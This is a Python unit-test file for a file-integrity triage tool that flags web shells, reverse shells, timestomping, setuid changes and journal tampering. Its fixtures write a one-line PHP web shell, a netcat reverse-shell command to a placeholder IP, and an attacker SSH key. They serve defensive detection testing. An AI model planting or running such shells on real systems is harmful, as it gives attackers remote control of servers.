import contextlib
import io
import json
import os
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

from argus import cli, journal
from argus.core import diff, snapshot
from argus.seal import load_key
from argus.triage import triage


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="argus-triage-"))
        self.root = self.tmp / "www"
        self.root.mkdir()
        self._env = {k: os.environ.get(k) for k in ("ARGUS_HOME", "ARGUS_KEY", "NO_COLOR")}
        os.environ["ARGUS_HOME"] = str(self.tmp / "home")
        os.environ.pop("ARGUS_KEY", None)
        os.environ["NO_COLOR"] = "1"
        self.write("index.php", "<?php echo 'hi';\n")
        self.write("wp-config.php", "<?php define('DB', 'x');\n")
        self.write("logs/access.log", "GET /\n")
        self.write("uploads/invoice.pdf", "%PDF-1.4\n")
        self.base = snapshot(self.root)

    def tearDown(self):
        for k, v in self._env.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        shutil.rmtree(self.tmp, ignore_errors=True)

    def write(self, rel, text, mtime=None):
        p = self.root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text, encoding="utf-8")
        if mtime is not None:
            os.utime(p, ns=(mtime, mtime))
        return p

    def later(self, rel):
        """An honest mtime: strictly after the baseline's."""
        return self.base[rel].mtime_ns + 10**10 if rel in self.base else None

    def findings(self):
        now = snapshot(self.root)
        return {f.path: f for f in triage(diff(self.base, now), self.base, now, self.root)}

    def run_cli(self, *argv):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = cli.main(list(argv))
        return code, out.getvalue(), err.getvalue()


class TestTriage(Base):
    def test_honest_edit_is_medium(self):
        self.write("index.php", "<?php echo 'hello';\n", mtime=self.later("index.php"))
        self.assertEqual(self.findings()["index.php"].severity, "medium")

    def test_timestomp_is_critical(self):
        self.write("wp-config.php", "<?php define('DB', 'evil');\n", mtime=self.base["wp-config.php"].mtime_ns)
        f = self.findings()["wp-config.php"]
        self.assertEqual(f.severity, "critical")
        self.assertTrue(any("timestomping" in r for r in f.reasons))

    def test_backdated_mtime_is_high(self):
        self.write("index.php", "<?php echo 'x';\n", mtime=self.base["index.php"].mtime_ns - 10**10)
        self.assertEqual(self.findings()["index.php"].severity, "high")

    def test_webshell_signature(self):
        self.write("uploads/x.php", "<?php system($_GET['c']); ?>\n")
        f = self.findings()["uploads/x.php"]
        self.assertEqual(f.severity, "critical")
        self.assertTrue(any("request input" in r for r in f.reasons))

    def test_reverse_shell_signature(self):
        self.write("backdoor.sh", "nc -e /bin/sh 198.51.100.1 4444\n")
        self.assertEqual(self.findings()["backdoor.sh"].severity, "critical")

    def test_double_extension(self):
        self.write("uploads/avatar.jpg.php", "<?php echo 1;\n")
        f = self.findings()["uploads/avatar.jpg.php"]
        self.assertEqual(f.severity, "high")

    def test_renamed_to_executable(self):
        (self.root / "uploads/invoice.pdf").rename(self.root / "uploads/invoice.php")
        f = self.findings()["uploads/invoice.php"]
        self.assertEqual((f.kind, f.severity), ("renamed", "high"))

    def test_log_removal(self):
        (self.root / "logs/access.log").unlink()
        self.assertEqual(self.findings()["logs/access.log"].severity, "high")

    def test_persistence_path(self):
        self.write(".ssh/authorized_keys", "ssh-ed25519 AAAA attacker\n")
        self.assertEqual(self.findings()[".ssh/authorized_keys"].severity, "high")

    def test_new_binary(self):
        (self.root / "tool").write_bytes(b"\x7fELF\x02\x01\x01" + b"\0" * 32)
        self.assertEqual(self.findings()["tool"].severity, "high")

    def test_plain_new_file_is_low(self):
        self.write("about.html", "<p>hi</p>\n")
        self.assertEqual(self.findings()["about.html"].severity, "low")

    @unittest.skipIf(os.name == "nt", "POSIX permission bits")
    def test_setuid_is_critical(self):
        os.chmod(self.root / "index.php", 0o4755)
        self.assertEqual(self.findings()["index.php"].severity, "critical")

    def test_sorted_most_severe_first(self):
        self.write("about.html", "x")
        self.write("backdoor.sh", "nc -e /bin/sh 198.51.100.1 4444\n")
        now = snapshot(self.root)
        fs = triage(diff(self.base, now), self.base, now, self.root)
        self.assertEqual(fs[0].path, "backdoor.sh")


class TestJournal(Base):
    def test_chain_and_tamper(self):
        key = load_key(create=True)
        jp = self.tmp / "j.jsonl"
        for i in range(3):
            journal.append(jp, key, "scan", changes=i)
        entries, problem = journal.verify(jp, key)
        self.assertEqual((len(entries), problem), (3, None))

        lines = jp.read_text().splitlines()
        jp.write_text("\n".join([lines[0], lines[2]]) + "\n")  # erase the scan that caught them
        _, problem = journal.verify(jp, key)
        self.assertIn("chain broken", problem)

        jp.write_text("\n".join(lines).replace('"changes":1', '"changes":0') + "\n")
        _, problem = journal.verify(jp, key)
        self.assertIn("edited", problem)


class TestCLIExtras(Base):
    def test_fail_on_threshold(self):
        self.run_cli("init", str(self.root))
        self.write("about.html", "x")  # low
        code, _, _ = self.run_cli("scan", str(self.root), "--fail-on", "high")
        self.assertEqual(code, cli.EXIT_CLEAN)
        code, _, _ = self.run_cli("scan", str(self.root), "--fail-on", "low")
        self.assertEqual(code, cli.EXIT_DRIFT)

    def test_accept_selected(self):
        self.run_cli("init", str(self.root))
        self.write("about.html", "x")
        (self.root / "logs/access.log").unlink()
        code, _, _ = self.run_cli("accept", str(self.root), "about.html")
        self.assertEqual(code, cli.EXIT_CLEAN)
        code, out, _ = self.run_cli("scan", str(self.root), "--json")
        paths = [f["path"] for f in json.loads(out)["findings"]]
        self.assertEqual(paths, ["logs/access.log"])

    def test_accept_unknown_file(self):
        self.run_cli("init", str(self.root))
        code, _, err = self.run_cli("accept", str(self.root), "nope.txt")
        self.assertEqual(code, cli.EXIT_ERROR)

    def test_verify_and_log(self):
        self.run_cli("init", str(self.root))
        self.run_cli("scan", str(self.root))
        code, out, _ = self.run_cli("verify", str(self.root))
        self.assertEqual(code, cli.EXIT_CLEAN)
        self.assertIn("journal chain intact (2 entries)", out)
        code, out, _ = self.run_cli("log", str(self.root))
        self.assertIn("init", out)
        self.assertIn("scan", out)

        jp = self.root / ".argus" / "journal.jsonl"
        jp.write_text(jp.read_text().splitlines()[1] + "\n")  # drop the init entry
        code, _, err = self.run_cli("verify", str(self.root))
        self.assertEqual(code, cli.EXIT_HERMES)

    def test_seal_break_is_journaled(self):
        self.run_cli("init", str(self.root))
        b = self.root / ".argus" / "baseline.json"
        b.write_text(b.read_text().replace("index.php", "index.phq"))
        self.run_cli("scan", str(self.root))
        entries, problem = journal.verify(self.root / ".argus" / "journal.jsonl", load_key())
        self.assertIsNone(problem)
        self.assertEqual(entries[-1]["event"], "seal_broken")

    def test_on_drift_hook_gets_json(self):
        self.run_cli("init", str(self.root))
        self.write("backdoor.sh", "nc -e /bin/sh 198.51.100.1 4444\n")
        sink = self.tmp / "hook.json"
        hook = (
            f'"{sys.executable}" -c "import sys,shutil; shutil.copyfileobj(sys.stdin, open(sys.argv[1], \'w\'))"'
            f' "{sink}"'
        )
        code, _, _ = self.run_cli("scan", str(self.root), "--on-drift", hook)
        self.assertEqual(code, cli.EXIT_DRIFT)
        payload = json.loads(sink.read_text())
        self.assertEqual(payload["worst"], "critical")


if __name__ == "__main__":
    unittest.main()
